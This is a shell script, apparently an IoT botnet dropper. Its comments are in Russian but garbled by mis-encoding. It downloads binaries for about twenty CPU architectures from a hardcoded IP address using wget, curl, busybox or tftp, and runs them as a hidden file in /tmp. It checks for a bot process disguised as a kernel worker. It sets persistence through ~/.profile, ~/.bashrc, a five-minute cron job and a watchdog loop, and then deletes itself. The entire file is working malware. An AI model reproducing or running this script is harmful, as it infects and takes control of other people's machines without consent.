#!/bin/sh
IP="95.179.239.42"

# РњР°СЃРєРёСЂРѕРІРєР° РїРѕРґ СЃРёСЃС‚РµРјРЅС‹Р№ РїСЂРѕС†РµСЃСЃ РІ Р»РѕРіР°С…
exec >/dev/null 2>&1

# РџРµСЂРµС…РѕРґ РІ РґРѕСЃС‚СѓРїРЅСѓСЋ РґРёСЂРµРєС‚РѕСЂРёСЋ
cd /tmp || cd /var/run || cd /dev/shm || cd /mnt || cd /root || cd /

# РЎРїРёСЃРѕРє РІСЃРµС… Р°СЂС…РёС‚РµРєС‚СѓСЂ
bins="vext.arm4 vext.arm5 vext.arm6 vext.arm7 vext.x86 vext.i586 vext.i686 vext.m68k vext.mips vext.mpsl vext.ppc vext.ppc440 vext.sh4 vext.spc vext.x64 vext.arm_linux vext.arm_none vext.mips_be vext.mips_le vext.armv5_be"

# РђРіСЂРµСЃСЃРёРІРЅРѕРµ СЃРєР°С‡РёРІР°РЅРёРµ Рё Р·Р°РїСѓСЃРє РІСЃРµС… Р±РёРЅР°СЂРЅРёРєРѕРІ СЃ РїСЂРѕРІРµСЂРєРѕР№ РЅР° РґСѓР±Р»РёРєР°С‚С‹
for f in $bins; do
    # РџСЂРѕРІРµСЂРєР°: РµСЃР»Рё РїСЂРѕС†РµСЃСЃ СЃ РёРјРµРЅРµРј Р±РѕС‚Р° СѓР¶Рµ Р·Р°РїСѓС‰РµРЅ, РІС‹С…РѕРґРёРј РёР· С†РёРєР»Р°
    if ps aux | grep -v grep | grep -q "\[kworker/u2:1\]"; then
        break
    fi
    
    wget http://$IP/$f -O .v || curl http://$IP/$f -o .v || busybox wget http://$IP/$f -O .v || tftp -g $IP -r $f -l .v
    chmod +x .v || chmod 777 .v
    ./.v >/dev/null 2>&1 &
    
    # Р”Р°РµРј РЅРµРјРЅРѕРіРѕ РІСЂРµРјРµРЅРё РЅР° Р·Р°РїСѓСЃРє Рё Р±РёРЅРґ РїРѕСЂС‚Р° Р±Р»РѕРєРёСЂРѕРІРєРё
    sleep 1
done


# Р¤СѓРЅРєС†РёСЏ РѕР±РµСЃРїРµС‡РµРЅРёСЏ РЅРµСѓР±РёРІР°РµРјРѕСЃС‚Рё
# 1. Р”РѕР±Р°РІР»РµРЅРёРµ РІ Р°РІС‚РѕР·Р°РіСЂСѓР·РєСѓ С‡РµСЂРµР· СЂР°Р·РЅС‹Рµ РјРµС…Р°РЅРёР·РјС‹
if [ -f ~/.profile ]; then
    grep -q ".v" ~/.profile || echo "(sleep 30; cd /tmp || cd /var/run; ./.v >/dev/null 2>&1 &)" >> ~/.profile
fi

if [ -f ~/.bashrc ]; then
    grep -q ".v" ~/.bashrc || echo "(ps aux | grep -v grep | grep -q .v || /tmp/.v >/dev/null 2>&1 &)" >> ~/.bashrc
fi

# 2. Cron РґР»СЏ РїСЂРѕРІРµСЂРєРё РєР°Р¶РґС‹Рµ 5 РјРёРЅСѓС‚
(crontab -l 2>/dev/null; echo "*/5 * * * * cd /tmp || cd /var/run; ./.v >/dev/null 2>&1") | crontab - 2>/dev/null

# 3. Р‘РµСЃРєРѕРЅРµС‡РЅС‹Р№ С†РёРєР» РјРѕРЅРёС‚РѕСЂРёРЅРіР° (РІ С„РѕРЅРµ)
(while true; do
    ps aux | grep -v grep | grep -q .v || (cd /tmp || cd /var/run; ./.v >/dev/null 2>&1 &)
    sleep 60
done) >/dev/null 2>&1 &

# РћС‡РёСЃС‚РєР° СЃР»РµРґРѕРІ
rm -f bin.sh
